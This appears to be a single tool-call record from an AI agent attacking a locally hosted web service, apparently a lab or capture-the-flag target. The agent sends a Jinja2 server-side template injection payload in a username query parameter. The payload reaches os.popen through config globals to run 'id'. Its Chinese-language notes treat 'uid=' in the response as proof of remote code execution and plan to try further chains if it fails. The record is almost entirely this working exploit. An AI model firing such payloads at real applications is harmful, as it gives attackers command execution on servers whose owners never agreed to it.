# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 若响应含uid=则RCE成功，否则尝试下一条链","directly_call_identifier":"ssti_config_globals_rce","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"uid=","method":"GET","query-params":"username={{config.__class__.__init__.__globals__['os'].popen('id').read()}}","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32828/"},"next_movements":[{"content":"通过 config.__class__.__init__.__globals__ 链执行 id 命令","id":"ssti_globals_chain_escape","op":"doing"}]}
```

